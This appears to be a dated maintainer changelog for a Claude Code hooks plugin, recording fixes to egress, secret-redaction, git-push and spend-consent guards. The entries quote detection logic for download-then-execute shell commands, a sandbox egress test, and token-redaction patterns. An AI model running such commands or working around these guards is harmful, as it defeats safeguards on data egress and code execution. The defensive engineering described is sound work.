Verdict probe `context-file-budget-guard-bypass` (trip: bypass + 18 KB Write -> `context`; control: small Write -> `silent`); unit cases pin the advisory text and the never-ask rule; `tests/skills/test-dream-index-budget.sh` pins the script on synthetic fixtures (21 cases) and fails on main.

(count 175 -> 176, 2026-08-31, #3727): `lifecycle/stray-playground-pages` added (SessionStart, async, 5 s). Three rules together made untracked explainer pages invisible: the glyph skill writes `docs/playgrounds/<category>/<slug>.html` and never stages it; `.gitignore` ignores `playgrounds/` globally and un-ignores `docs/playgrounds/`, so the pages are untracked AND un-ignored; and the CI playground gate treats both `docs/playgrounds/` and `docs/<type>--<slug>/` as INERT, so no gate ever sees them. Five such pages were found by hand on 2026-08-30 (#3706 recurred as #3727). The hook runs `git --no-optional-locks status --porcelain=v1 --untracked-files=all -z -- docs/playgrounds 'docs/*--*'` (3 s bound; silent on any git failure, no repo, or timeout), keeps `??` entries under the two roots, drops anything younger than the threshold (1 h, `ORK_STRAY_PLAYGROUND_MIN_AGE_HOURS`), and reports up to ten paths with their age as SessionStart `additionalContext`, advisory only, with the two resolutions (commit on a branch plus a Lab manifest entry, or delete). Once per session: `.claude/state/stray-playgrounds-<sid>.json`, read back after writing, siblings older than 7 days unlinked; opt-out `ORK_NO_STRAY_PLAYGROUND_CHECK=1`. SessionStart rather than Stop because at Stop the page the session just wrote is minutes old, so any threshold is zero or meaningless; the forgotten page is the one the NEXT session finds an hour later. `bin/stop-uncommitted-check.mjs`, which already counts untracked files anonymously, was left alone: it is a release-please governed file. Tests run on a real temp git repo with backdated mtimes (`__tests__/lifecycle/stray-playground-pages.test.ts`, 11 cases); the first case fails on main, where the hook does not exist. The verdict-probe harness cannot git-init or backdate, so the real-runner check is the vitest file rather than a probes.json entry.

(superseded 2026-11-22, #5349): the `ORK_TASK_NUDGE_MAX_UNANSWERED` cap described in the next entry is removed. `lib/task-nudge-gate` now allows one unprompted task-tracking nudge per session across `prompt/multi-step-task-nudge`, `pretool/task/task-existence-gate` and `posttool/task/agent-task-auto-register`. The prompt and Agent dispatchers spend it only when the text is delivered, so a permission ask or the prompt token budget leaves it unspent. Explicit todo-list asks keep their #3733 bypass, and no nudge fires without a session id or once the session has a task.

(count unchanged at 176, 2026-08-31, #3733): `prompt/multi-step-task-nudge` gives up after N unanswered prompts. Its permanent silencer keys on a TaskCreated event in `.claude/logs/task-creations.jsonl`, which cannot occur in a session whose tool set has no TaskCreate (dispatch-style sessions), so the nudge re-fired every 6th qualifying prompt for the whole session and told the model to call a tool it did not have (observed 2026-08-25). `HookInput` carries no tool list, so the fix is a cap keyed to this session's own non-usage: after `ORK_TASK_NUDGE_MAX_UNANSWERED` qualifying prompts (default 3, clamped 2..1000, read once at module load) with zero TaskCreated events, one final line fires, conditionally worded ("if TaskCreate is available ... if it is not in this session's tool set, disregard; this nudge stays silent for the rest of the session"), and the nudge is silent thereafter. The full nudge no longer asserts the tool exists either. Explicit asks ("todo list", "organise the session") still fire past the cap, conditionally worded. State stays in the existing per-session counter file, so `qualifyingPromptCount` (the Stop-side telemetry denominator) keeps advancing while capped, and a TaskCreated before the cap restores the normal silencing with no new code. The fix lives on the branch a task-less session actually reaches and is verified by postcondition on such a session: the throttle test that expected the 7th prompt to re-fire now expects `[T,F,T,F,F,F,F]` and fails on main.

(count unchanged at 175, 2026-08-30, #3817): `bin/run-hook.mjs` imported its dist bundle by bare absolute path (`import(join(dist, name + '.mjs'))`), which win32 rejects with `ERR_UNSUPPORTED_ESM_URL_SCHEME` because Node reads `C:` as a URL scheme, and the surrounding catch called `silentExit()`: `{"continue":true,"suppressOutput":true}`, exit 0, no stderr, and no hook-timing row, since `trackHookTriggered` is only reached from `runHook()` and stdin was never read. So through the dispatcher every hook no-oped on Windows, including the security guards, while `windows-smoke.yml` stayed green because its one functional step piped a benign command in and asserted `$LASTEXITCODE -eq 0`, which a dead dispatcher satisfies exactly as well as a live one. Found by the contributor of #3815 while running that PR's integration test on Windows. Fix, three parts: the import goes through `pathToFileURL(bundlePath).href` (the dead, never-called `loadBundle()` that carried the same defect is deleted); the catch now distinguishes the two load outcomes, absent file (still silent, the legitimate not-built case) from present-but-unloadable, and the second writes one stderr line naming the file and the error, a synchronous hook-timing row with its own verdict `bundle-error` (a caught load error must never render as the same field value a pass uses; the row builder is now one shared `timingRow()` so the two writers cannot drift), and exits 2 for `SECURITY_HOOKS` and `--rewake` entries or 1 otherwise, nothing on stdout; and the Windows job gained a step that runs the `bash-catastrophic-rm-deny` verdict probe through the src-built runner (`PLUGIN_ROOT=src`) and asserts `deny`, so the dispatcher's liveness on Windows is now measured rather than inferred from an exit code. `tests/hooks/verdict-probes/run-probes.mjs` mirrors the new verdict (a non-zero exit with no envelope and the stderr signature classifies as `bundle-error`, not the ambiguous `silent`). Unit suite `__tests__/bin/run-hook-bundle-error.test.ts` copies the runner into a private tree with a dist file that is a SyntaxError on import (win32 is not available locally; a synthetic unloadable bundle throws on every platform) and pins exit 2 + stderr + row for a security hook, exit 1 for a plain hook, exit 2 with `--rewake`, and the absent-bundle case staying silent with exit 0 and no row; the first three fail on main, the fourth passes on both, which is the control. Fail-closed on a corrupt install is intended: a security guard that cannot load blocks Bash until the plugin is rebuilt, and the stderr line says how.

(count unchanged at 175, 2026-08-30, #3725 via #3815, external contribution): `skill/redact-secrets` read `tool_result || output`, two legacy aliases, and never `tool_response`, the field CC sends on PostToolUse (`types.ts`, #3418; `posttool/secret-handler.ts:60` had read `tool_response` first for exactly this reason). On every real payload the read came back empty, the hook returned silent success, and none of this layer's patterns, the #3589 GitLab family included, had ever matched production output; the unit suite stayed green because every fixture fed `tool_result`. The fix is the one-line read order `tool_response || tool_result || output`, plus two unit cases and an integration test that drives the BUILT bundle two ways (spawning `bin/run-hook.mjs` with a CC-shaped payload and asserting the `::warning::` on stderr; importing `dist/skill.mjs` in-process) and skips itself when the bundle is absent. Verified at review by running that integration test against main's bundle: 2 of 3 fail, so the test measures the fix and not the mock; on the PR head 70/70 and typecheck clean. The contributor also found, and kept out of scope, that `run-hook.mjs` imports its dist bundle by bare absolute path, which throws `ERR_UNSUPPORTED_ESM_URL_SCHEME` on win32 and is swallowed into silent success, so through the dispatcher every hook no-ops on Windows; tracked as #3817. This entry and the Lab playground are the maintainer's paperwork for a fork PR (the playground gate exempts fork PRs by design).

(count unchanged at 175, 2026-08-30, #3806): the "CLAUDE_ENV_FILE Pattern" section claimed exports from a SessionStart/ConfigChange hook reach "all future hook invocations in the session". Measured on CC 2.1.251 (the #3322 build first designed its sandbox-posture publisher on that claim): the export reaches the Bash tool's environment and no later hook, sync or async, plugin or `--settings`, dispatcher sub-hook or top-level. Consumer audit, decided per consumer as the issue asked: `config-change/settings-reload` was the only writer, and it already wrote a flag file alongside the export, which `lib/env.ts` `getLogLevel()` already read as its step 4; so `/debug` propagation was never broken, but its comments called the dead channel "primary" and the live one a "fallback", inverted. `session-env-setup` writes JSON state files, not exports; `cache-break-detector`'s header said its shape hash was "persisted via CLAUDE_ENV_FILE" while the code has always used a turn-state file; every other `ORK_*` variable hooks read is operator-set. No code path changed: the env-file append is kept because a shell command Claude runs does see `$ORK_DEBUG`, which is a real reader. The README section, the `When to Use` table, the example and the constraints now state the measured scope, with the observer table as the repro; the three comments say which reader each channel serves. Whether the hook-side blindness is a CC defect or the feature's intended scope is unsettled upstream and is not claimed either way here.

(count unchanged at 175, 2026-08-30, #3804): `skill/cross-instance-test-validator` became a real Stop-time check. It was registered on `Stop` (async, `asyncRewake`) but read `tool_input.file_path` and `tool_input.content`, fields a Stop payload never carries, so it returned silent success on every invocation and its block path had never executed in production; the verdict probe measured `trip=silent` and carried it as the suite's one `xfail`. The unit suite was green throughout because it built the PostToolUse payload the registered event does not deliver (the #3801 / #959 class). The set of files to validate now comes from `.claude/state/edit-history.jsonl`, which `posttool/write/edit-history-tracker` already appends on every Write/Edit/MultiEdit with the writing session's `sid`, so the read is scoped to the stopping session (#2919) and each file's content is read from disk at Stop time. Findings are remembered per session in `.claude/state/test-coverage-reported-<sid>.json` so a file the operator chose to leave untested blocks once, not on every later turn; `stop_hook_active` short-circuits so a block cannot re-enter (the CC 2.1.78 loop shape); a file with no exports, a deleted file, a test file and a non-code file are skipped. Test discovery gained the MIRRORED layout (`src/__tests__/skill/x.test.ts` for `src/skill/x.ts`, walking ancestors up to the project root for `__tests__/`, `tests/` and `test/`, plus the Python `tests/` equivalents): without it the hook would have blocked every ork hook author at Stop, since this repo mirrors its tests rather than placing them beside the source. Warnings for a present-but-incomplete test file use `systemMessage` (a Stop-legal key) instead of `outputWithContext`, whose hardcoded `hookEventName: PostToolUse` the output guard strips on Stop (#1794). The single-file payload shape is still honoured when present, so a PostToolUse dispatch would work without another rewrite. The probe's `xfail` marker is removed; its trip seeds `edit-history.jsonl` with the runner's session id and asserts `block`, and its control adds `src/svc.test.ts` and asserts `silent`. The unit suite was rewritten on the real filesystem (temp project dir, seeded history, Stop payload), with cases for the re-entry guard, the once-per-session marker, cross-session isolation, the mirrored tree, relative history paths, and the legacy dispatch.

(count unchanged at 175, 2026-08-30, #3322 sandbox posture): `pretool/bash/network-egress-guard` stands its ASK tier down when CC's own Bash sandbox is on with a network policy (`lib/sandbox-posture.ts` resolves `sandbox.enabled` and `sandbox.network.{allowedDomains,deniedDomains,strictAllowlist}` across the four settings scopes in CC precedence); the DENY tier is unchanged and unknown posture keeps the full guard. The retirement gate in the guard's header was met by observation, not by reading: a `claude -p` run with `sandbox.enabled: true` and an allowlist of github.com had `curl https://example.com` answered `CONNECT tunnel failed, response 403` with a `<sandbox_violations> deny network-outbound example.com:443` block; the same command with the sandbox off reached the host. The first design published the posture at SessionStart through CLAUDE_ENV_FILE and was measured dead (#3806: exports reach the Bash tool env, never a later hook), so the guard reads the settings files itself (four existsSync calls, sub-millisecond). The existing egress suite pins `ORK_SANDBOX_ENABLED=unknown` so it tests the tiers, not the machine it runs on.

(count unchanged at 175, 2026-08-29, verdict probes): `bin/run-hook.mjs` records a `verdict` field on every hook-timing line (deny/ask/allow/defer/block/context/silent/error), and `tests/hooks/verdict-probes/` drives 17 decisive hooks through the real runner with trip and control fixtures, asserting the verdict. Day-one findings, both fixed here: `pretool/write-edit/sync-write-edit-dispatcher` merged only additionalContext and updatedInput, so a sibling's `ask` (file-guard, context-file-budget-guard) was discarded and both guards had been inert in production since #2947; `pretool/bash/git-validator` returned early on a non-protected session branch, so `git push origin HEAD:main` from a feature branch was allowed. One tracked as known-dead: `skill/cross-instance-test-validator` on Stop reads a tool_input a Stop payload never carries (#3804). See "Verdict probes" above.

(count unchanged at 175, 2026-08-29): `asyncRewake` on the three async hooks that compute a block verdict (`posttool/write/stale-import-detector`, `skill/coverage-threshold-gate`, `skill/cross-instance-test-validator`), plus a `--rewake` flag on `bin/run-hook.mjs` that maps `continue: false` to exit 2 with the reason on stderr. Before, an async block was inert by CC design and its JSON waited for a next turn; now CC wakes Claude with the finding the moment the verifier finishes. Mechanism measured on 2.1.251 and 2.1.248 through a scripted loopback Messages API (nonce delivered in the next request under asyncRewake, never under plain async); the field's support cannot be read from `plugin validate`, which also passes a bogus field name. See "asyncRewake: a background verdict that interrupts" under Async Hooks.

(count 171 -> 175, 2026-08-29): `PreModelSwitch` and `PostModelSwitch` adopted (#3789, CC 2.1.251). The standing rule "no Fable spend without consent" had one door guarded, `pretool/task/fable-spend-consent` on an agent SPAWN pin, and none on the other door, the session itself moving onto the premium tier via `/model`, the picker or the SDK's set_model. 2.1.251 added a hook at exactly that seam. `lifecycle/model-switch-consent` (PreModelSwitch, sync, 10s) answers `permissionDecision: ask` when `to_model` is Fable or Mythos and the session is not already on that tier, quoting CC's own `estimated_cache_write_usd` when non-zero; within-tier moves and `ORK_FABLE_OK=1` pass silently, and like the spawn gate it is deliberately NOT skipped under bypass mode (spend consent is not a permission). `lifecycle/model-switch-telemetry` (PostModelSwitch, async) appends one line per switch to `~/.claude/analytics/model-switch.jsonl` and never writes stdout context (exit-0 stdout on that event is shown to Claude). Both events also get the webhook forwarder, hence +4. The payload contract was MEASURED, not read from docs, which still do not list the events: a stdin-dumping hook on a real 2.1.251 `-p` session running `/model claude-opus-5` captured `from_model, to_model, requested_model, source ("command"), context_tokens, prompt_cache_warm, cache_ttl, estimated_cache_write_usd, pricing`, and the binary's hook registry describes output as "JSON permissionDecision allow/deny/ask as for PreToolUse; exit 2 blocks" with matcher on `to_model`. The same release put staleness on SessionStart resume payloads; measured fields are `seconds_since_last_response, context_tokens, prompt_cache_likely_expired, estimated_cache_write_usd, session_title` (NOT the `staleness_ms` the binary's string table suggests; that key is the device bridge's). `lib/session-staleness.ts` owns all readers; `sync-session-dispatcher` now records the resume fields in `session-start-perf.jsonl`, and `session-handoff-injector` skips a resume that came back within 30 minutes onto a cache CC reports warm (conversation intact, nothing to re-orient), still injecting on cold or long-idle resumes. Types, the three event allowlists (`tests/hooks/test-hook-structure.sh`, `tests/schemas/test-plugin-schema.sh`, `spec/cc-output-keys.spec.yml`) and `permissionDecision`'s event set were extended for the new event names, which they rejected before. One of those allowlists is load-bearing at runtime, and the end-to-end run is what proved it: with `PreModelSwitch` absent from `EVENTS_WITH_HOOK_EVENT_NAME` in `bin/cc-output-keys.generated.mjs`, `output-guard.mjs` stripped the hook's `hookEventName`, CC reported `Hook JSON output validation failed — hookSpecificOutput is missing required field`, and the switch to Fable PROCEEDED, i.e. the consent gate failed open while every unit test was green (58/58). Adding the event to the generated module (and to `KEY_EVENTS` for `permissionDecision`/`permissionDecisionReason`) turned the same `claude -p "/model claude-fable-5"` run into `Model switch to Fable 5 was blocked by a PreModelSwitch hook: …`, with `ORK_FABLE_OK=1` allowing it and a non-premium switch untouched. The lesson is the #3770 class seen from the other side: a hook whose envelope the guard strips is not a hook that blocks, and only a trace-and-observe run can tell the two apart.

(count unchanged at 171, 2026-08-28, second entry): `bin/run-hook.mjs` could run a hook TWICE in one process, putting two envelopes on stdout. Three stdin handlers can start the hook; `end` (:442) and `error` (:459) both guard on `stdinClosed`, while the `data` handler's >512KB truncation branch (:421) SET that flag and never read it. So after the 100ms timeout had already run the hook against an empty payload (#3415, a slow producer losing the stdin race), a late oversized payload (#620, an image paste) ran it again, and stdout became `{"continue":true,"suppressOutput":true}` twice over: starts with `{`, fails `JSON.parse`. Measured across six stdin shapes; only the two that CONJOIN a post-timeout arrival with an over-cap payload double-emit, including the multi-chunk variant where a later chunk re-entered the branch after the threshold was already crossed. CC 2.1.248 is why this surfaced now: it changed hook stdout that looks like JSON but does not parse from silently-treated-as-plain-text into a reported hook error whose result is DISCARDED. The defect predates that release, and under the old behaviour the doubled envelope was handed downstream as plain text, which on UserPromptSubmit and SessionStart is the context channel, so it was being injected as prompt text rather than read as a result. Fix is the one-line sibling guard the other two handlers already had. The three existing tests in `run-hook-stdin-timeout.test.ts` could not have caught it on two independent counts: they call `child.stdout.resume()` and assert only on stderr and the exit code, and they exercise the two conditions separately rather than together. The new conjunction test asserts on stdout and is a verified positive control (guard removed: 1 failed / 6 passed; guard present: 7 passed), with two negative controls for the over-guarding failure mode.

(count unchanged at 171, 2026-08-28): `lifecycle/cc-version-check` had never produced an outcome other than silence, and `lifecycle/session-registrar` had never recorded a CC version. Both read `process.env.CLAUDE_CODE_VERSION`, which CC does not set in the hook environment. The corroborating measurement is the local `sessions.db`: `cc_version` is NULL in 3542 of 3542 rows, i.e. every session ever registered on this machine. `cc-version-check` returned `outputSilentSuccess()` on the unset branch, so a check that had never once run was byte-identical, to any reader, to a check that passed — the support-floor warning and the adoption nudge have therefore never fired for anyone since M130 #1487 shipped them. New `resolveRunningCC()` tries env first (kept: cheapest, and the documented contract), then a bounded 64KB scan of `transcript_path` for the `"version"` field CC stamps on user/assistant/system/attachment records (authoritative for the running session; absent on the first record, hence a scan rather than a first-line read), then the version embedded in the `claude` launcher's realpath (`.../versions/<x.y.z>`, deliberately weakest: it reports what the launcher points at NOW, and three versions are commonly installed side by side). When every source misses, the hook now says the check did NOT run instead of returning success — could-not-observe is its own outcome, which is the same rule `labs-version-probe` already applies to a failed probe. A second, stacked defect surfaced while testing the first: the adoption-nudge branch used `outputPromptContext`, which hardcodes `hookEventName: 'UserPromptSubmit'`, so the runner strips it on a SessionStart hook (`stripped additionalContext from unknown response`, #1794) and the nudge would have been discarded even once a version resolved. Both branches now use `outputSessionStartContext`, matching sibling SessionStart hook `session-registrar`. The first bug hid the second for the same reason throughout: nothing downstream of the unset env var ever executed. Verified end to end through `bin/run-hook.mjs` with the variable unset, which is production's only condition: `hookEventName: SessionStart`, and the real nudge text naming CC 2.1.250 against matrix head 2.1.241. Tests: the old `silent success when CLAUDE_CODE_VERSION is unset` case asserted the defect AND passed vacuously (it checked only `systemMessage`, a field that branch never populated either before or after), and is replaced by three cases covering the unresolvable branch, transcript resolution, and the `hookEventName`.

(count unchanged at 171, 2026-08-25): `subagent-stop/empty-result-detector` added (#3739), dispatched through `sync-subagent-stop-dispatcher` rather than as its own `hooks.json` entry, so the stamped registration count stays 171 while the entries-map handler total moves 193 to 194 (the two numbers count different things and `split-bundles.test.ts` carries that note). It flags the case where a subagent finishes with `status: completed` while emitting no final assistant text: the parent then sees a completion notification with an empty or preamble-only result, which reads as "found nothing" when it means "the delegation failed and its work is stranded" (four agents in one session, two with real work, one having committed a fix locally that was never pushed). Detection reads `agent_transcript_path` (already proven deliverable by `skill-channel-tracker` and `subagent-scope-auditor`) and classifies the tail into three verdicts, `delivered` / `empty` / `unobservable`; keeping `unobservable` distinct is the load-bearing part, because collapsing an unreadable transcript into "empty" is precisely what made `output-validator` a kill-switch (#3200) by erroring on every row. Measured base rate before shipping, across 2,735 real subagent transcripts on one machine: 2,638 delivered, 97 empty (3.5%), 0 unobservable; the empty tail is a `tool_result` 81 times, a `tool_use` 11 and a `thinking` block 5, so the dominant shape is an agent stopping the moment a tool returns, and guard denials are a minority trigger rather than the cause. The compiled classifier reproduces that split exactly against an independent Python pass over the same corpus. It deliberately never returns `continue: false`: the dispatcher short-circuits on a blocking result and would starve every hook behind it, and stop hooks re-feeding the model caused the CC 2.1.78 infinite loop, so the hook makes the failure loud via `systemMessage` and does not attempt to recover text that no longer exists.

(count unchanged at 171, 2026-08-24, third entry): GitLab token prefixes added to ork's three redaction layers (#3589, the one confirmed real finding of the CC-adoption sweep). CC 2.1.232 started redacting GitLab tokens inside its own sandbox for `glab`; ork drives `glab` from `create-pr`, `review-pr`, `fix-issue` and `chain-patterns/references/pr-from-platform.md`, yet all three of its own layers stopped at GitHub/Slack/AWS/OpenAI/Anthropic: `posttool/secret-handler/patterns.ts` (BOUNDED, in-place redaction), `skill/redact-secrets.ts` (API_KEY_PATTERNS) and `lib/crypto.ts` (`sanitizePayload`). Each now carries a `gl(pat|ptt|dt|rt|oas|agent|imt|soat|cbt|ft|ffct)-` family pattern with a 20+ char tail, and each has a test: four `gitlab-token` seeds in `fixtures/positive-seeds.ts` driven through the secret-handler positive-seed loop, a `sanitizePayload` case, and rows in the redact-secrets PAT table. The issue's keyword-matched skills (security-patterns, github-operations) were false positives and are untouched.

(count unchanged at 171, 2026-08-24, second entry): `instructions-loaded/debt-surfacer` became a reader instead of a scanner (#3708, sibling of #3705). It ran `execSync("grep -rnE …")` across 30 file extensions over the entire consuming repo on every `instructions-loaded` event, i.e. once per session start; measured at 28.2% CPU per hook process on a machine at load 107 that had kernel-panicked twice. Rate-limiting was a non-fix because there is no interval to limit: the multiplier is SESSION COUNT, and a panic reboot restarts every session at once so the scans land together on a cold machine. New `lib/debt-ledger.ts` owns a cached ledger (`getCacheDir()/debt-ledger.json`, a new `paths.ts` helper: `CLAUDE_PLUGIN_DATA/cache` else `.claude/memory/cache`) keyed on `git rev-parse HEAD`; the read path is one rev-parse plus one file read, O(1) per session. The load-bearing rule: a session-start banner is advisory, so a HEAD-old ledger is served as correct output, not treated as a miss. On a genuine miss (no ledger, or HEAD moved) exactly ONE process rebuilds it under a pidfile lock (`lib/pidlock.ts`, new, extracted from the #3705 aggregator so the two hooks share one lock implementation rather than two mirrors); contending sessions serve the stale ledger or stay silent, so the post-reboot storm collapses to a single scan. The rebuild uses `git grep -n -E -I --untracked` with extension pathspecs and `:(exclude,glob)` dirs (index-aware, skips ignored trees for free; exit 1 is an empty result, not an error) and falls back to argv-form `grep -r` outside a repository, both via `execFileSync` with no shell. `posttool/write/debt-marker-tracker` now calls `updateLedgerForFile` after each Write/Edit: it replaces that ONE file's entries (and drops the file when it carries zero markers), an O(1) producer that keeps the ledger current mid-session without a rescan; the HEAD key is deliberately untouched so an edit never masquerades as a rebuild. Tests: `debt-ledger.test.ts` (11) pins cache-hit = zero scans, HEAD-miss = exactly one scan, live-lock = stale ledger and zero scans, scan failure = stale, non-git fallback, and the per-file producer; `debt-surfacer.test.ts` was rewritten to test the renderer over a mocked ledger. `stop/security-scan-aggregator` switched to the shared pidlock with its own lock tests unchanged and green.

(count unchanged at 171, 2026-08-24): `stop/security-scan-aggregator` rewritten because the #905 "parallel + timeout" fix was inert (#3705). All five scans were synchronous, `runWithTimeout` invoked each `scanFn()` inside the Promise executor so `Promise.all` received already-settled promises and the scans ran strictly sequentially, and the 45s timers could never preempt a blocked event loop, leaving the real bound at the inner `execFileSync` timeouts (~660s worst case, the exact behavior #905 claimed to eliminate). Separately measured at 65.8s/event and ~86% of all hook time, with two concurrent instances observed, because nothing locked. The rewrite makes each control real instead of re-asserting it: scans now use async `execFile` where the 45s kill is enforced by child_process itself rather than a racing timer; a machine-wide pidfile lock (`$TMPDIR/ork-security-scan.lock`, stale-stolen after 15 min or on a dead holder pid) collapses N concurrent sessions into ONE scan; a `git status --porcelain` gate skips the scan entirely on a clean tree; `semgrep --config auto` is gone (it fetched a rule registry over the network on every Stop) and semgrep now runs only against a local config, with `--metrics=off`; the secret scan is bounded at 5,000 files and yields to the event loop per directory so the child timeouts stay enforceable, recording `files_scanned`/`truncated` in its output instead of silently walking forever. The `find | head` shell-out in the bandit gate was replaced with a depth-bounded readdir walk. New `__tests__/stop/security-scan-aggregator.test.ts` pins the three behaviors that make the rewrite real (clean-tree skip, live-lock skip with the holder's lock preserved, dead-lock steal with release after scanning) plus a dirty-tree scan producing the aggregated report; the old code had no dedicated test, which is part of how an inert fix shipped and survived.

(count unchanged at 171, 2026-08-22): `pretool/bash/network-egress-guard` false-positive fix (#3632). A quoted heredoc (`<<'SH' … SH`) writing a local script was prompting "Downloads a script from the network and then executes it", with nothing remote ever executed. Two facts compose into the bug. `normalizeSingle` replaces every newline with a space, and `STAGED_RUN_RE` is written with `[^\n]*?` spans that assume those newlines survive as boundaries; once they are gone the spans run the whole flattened command, so a `curl -o` on one heredoc body line pairs with an unrelated `bash <file>` many lines later. The hook's own quote-aware view `egressDenyScanView` knows `"` and `'` but has no heredoc case, so body bytes reached the scan verbatim. Fix applies the precedent the sibling `dangerous-command-blocker` already uses at its pipe-to-shell check (#3098): `blankQuotedHeredocBodies` runs before the quote view, because a quoted delimiter disables all shell expansion and makes the body inert payload, exactly like a single-quoted string. UNQUOTED heredocs are shell-expanded and are deliberately left untouched, so this narrows the guard rather than weakening it — the added test asserts a staged run sitting OUTSIDE any heredoc still ASKs.

(count unchanged at 171, 2026-08-17): `pretool/task/workflow-agenttype-advisor` behavior change — partial typing no longer mutes the nudge. The 2026-07-24 hook stayed silent when ANY stage set `agentType`; under that rule plus opt-in doc framing, the generic workflow-subagent bucket grew 394 → 2,612 spawns/30d (6.6×, 41% of ALL spawns; specialist share of the addressable set fell 44.2% → 25.6% vs the 2026-06-23 baseline). The advisory now counts (`N of M agent() stage(s) untyped`) and goes silent only at full coverage, and the message states the flipped default: every fan-out stage names a specialist; a generic stage carries a comment saying why. Same change flips `dynamic-workflow-patterns.md` §agentType to default-first, types `heal-loop.js`'s run stage as `ork:test-generator` (matching its repair stage), and documents `skill-fitness.js` as the deliberate-generic exception.

(count unchanged at 171, 2026-08-17): `lifecycle/stale-cache-cleanup` was registered in both `hooks.json` and `entries/lifecycle.ts`, so it fired at every SessionStart, and it had reclaimed nothing ever. Its `CACHE_DIR` was hardcoded to `.../plugins/cache/orchestkit/ork`, while every prerelease install lives under `orchestkit/ork-alpha`. `readdirSync` threw ENOENT, a bare `catch {}` swallowed it, and the hook returned success. Measured on a real machine before the fix: 15 versions, 184MB, none reclaimable. This is the #959 class inverted, a hook that is fully wired and still dead, which no registry-closure test can catch because the registration is correct; only the path is wrong. It now enumerates the channels under the marketplace root instead of assuming one. A second defect was found while fixing it: `.in_use` is **not** a boolean marker but a directory of `<pid>` files holding `{"pid":N,"procStart":"..."}`, and the old "keep the 2 newest" policy consulted it not at all. Measured: 39 entries across 15 versions, 11 live and 28 stale, with live sessions spread across two different versions. Had the path been correct, that policy would have deleted a plugin out from under a running session. The hook now keeps any version held by a live pid regardless of age, and fails **closed** (unreadable `.in_use` counts as held) because over-retaining costs disk while under-retaining breaks a live session. Covered by `tests/hooks/test-stale-cache-cleanup.sh`, which drives the shipped bundle through `run-hook.mjs` against a fixture `HOME` rather than the TS source, since a source-level test with its own fixture would have mirrored the wrong constant instead of catching it.

(216 → 171, 2026-08-14): removed the `hooks:` block from all 33 agent frontmatters (#3461, EPIC A). CC's plugin-agent loader walks a fixed key array `[permissionMode, hooks, mcpServers]` and warns-and-ignores each one it finds set — verified by byte-offset read of the 2.1.227 binary at offset 91099675, identical on 2.1.226. So every `hooks:` declaration ork shipped was inert, which is why `agent/restrict-bash` had never executed once across 193,606 hook-timing rows despite reading like a Bash allowlist. **Nothing was orphaned:** all 14 referenced implementations stay live through `pretool/bash/sync-bash-dispatcher` and the `entries/` maps, which is the real wiring; the frontmatter block was a redundant second declaration on top of it. The count drop is honest rather than a loss of behavior — 45 of the advertised 216 were declarations CC never read. `hooks` was also dropped from both `KNOWN_AGENT_FIELDS` allowlists in `scripts/eval/static-analysis.sh`, so re-adding it to a plugin agent now warns instead of passing silently.

Scope note, because this is easy to over-read: the key is inert **only for plugin agents**. Copied into a consumer's own `.claude/agents/`, `hooks:` works exactly as documented, which is what the agent-hooks skill and its eval describe. The fix was never "the feature is broken", it was "we were declaring it at the wrong level".

(count unchanged at 171, same PR): deleted six hook implementations that CI then proved were already unreachable — `pretool/bash/changelog-generator`, `ci-simulation`, `conflict-predictor`, `pre-commit-simulation`, `version-sync`, and `skill/merge-readiness-checker`, plus their six test files and their `entries/` registrations. Removing the frontmatter above did not orphan them; it **revealed** them. Each sat in the entries map with no `hooks.json` entry and no dispatcher fan-out, which is exactly the #959 class this README warns about — *"a hook in the entries map but missing from `hooks.json` is never invoked."* Their only apparent reachability was agent frontmatter, and `test-hook-registry-closure.sh` counts that as a dispatch path, so an inert source had been masking six dead hooks. The count is unchanged precisely because they were never in `hooks.json` to begin with.

All six were one batch: 73–169 lines each, advisory `additionalContext` suggestion hooks written against CC 2.1.7–2.1.9 in two April 2026 commits, untouched since. Five are superseded by machinery that demonstrably works — release-please owns the changelog, a real pre-commit hook runs on every commit, pre-push runs the security suite, `bin/validate-counts.sh` checks version consistency, and `/ork:verify` is the merge-readiness product. The sixth, `conflict-predictor`, had no live equivalent but was a four-month-cold advisory that never fired; if conflict prediction is wanted it deserves a fresh design against current CC rather than a revival of an unwired 2.1.9-era draft. Seven test functions in `tests/unit/test-git-enforcement-hooks.sh` were removed with them, including one asserting `changelog-generator` was "wired to release-engineer" — a connection the runtime never read.

Also fixed here: `bin/count-hooks.sh` could not survive a zero count. Its `grep -rch … | awk` pipeline ran under `set -euo pipefail`, so when the agent directory matched nothing grep exited 1, `pipefail` propagated it, and `set -e` killed the script before its final `echo` — leaving `TOTAL` unbound in every caller (`stamp-counts.sh` died with `TOTAL: unbound variable`). It now inspects grep's three-valued exit: 1 counts as 0, and anything ≥ 2 still fails loudly with grep's own stderr rather than silently reporting zero hooks.

(count unchanged, 2026-08-13): deleted the dead custom-pipeline mechanism (#3352), an owner-decided DELETE after two independent re-verifications. `detectPipeline()` (`lib/multi-agent-coordinator.ts:227`) was reachable code but unreachable behavior: `isAgentTeamsActive()` yields to native CC Agent Teams whenever `CLAUDE_CODE_EXPERIMENTAL_AGENT_TEAMS=1` — which ork's own doctor (`skills/doctor/references/settings-posture.md`) recommends setting — so the trigger loop never ran. Telemetry across every rotated 2026-08 log: 699 checks = 699 Teams-yields = 699 no-trigger results, 0 detections; the last successful detection was 2026-01-23. Deleted `lib/multi-agent-coordinator.ts` (412 lines), `prompt/pipeline-detector.ts` (139 lines) and its test (627 lines, 23 tests), plus the three zero-caller `task-integration.ts` functions `updatePipeline`, `completePipelineStep`, and `getPipelineByType` (the last actually lived in the deleted `multi-agent-coordinator.ts`). Edited `entries/prompt.ts` (dropped the re-export and the legacy override-compat registration), `prompt/unified-dispatcher.ts` (dropped the dispatcher registration — this was the only wiring; `pipeline-detector` was never a `hooks.json` entry, so `hooks.json` and the stamped hook count are unaffected), and `subagent-stop/feedback-loop.ts` (dropped the pipeline-aware routing branch in `getDownstreamAgents`, keeping the static mapping fallback — telemetry shows it was the only branch that ever executed, since `getActivePipeline()` can never return a running pipeline while the sole `registry.pipelines` writer sits behind the same starved trigger loop). `PipelineExecution` and the `registry.pipelines` field stay, deliberately: `registerPipeline`/`getActivePipeline` in `task-integration.ts` still read/write them for `task-existence-gate`, and #3353 owns the decision on whether `registry.pipelines` itself goes away. `PipelineType`/`PipelineStep`/`PipelineDefinition` (in `orchestration-types.ts`) are now unreferenced outside their own declarations but were left in place for the same reason. Confirmed second-order defect, filed separately: `task-existence-gate` Case 3 (`pretool/task/task-existence-gate.ts:101-107`) blocks on `getActivePipeline()` being truthy, which was already structurally unreachable before this change — CLAUDE.md's "blocks them in active pipelines" claim was already false.

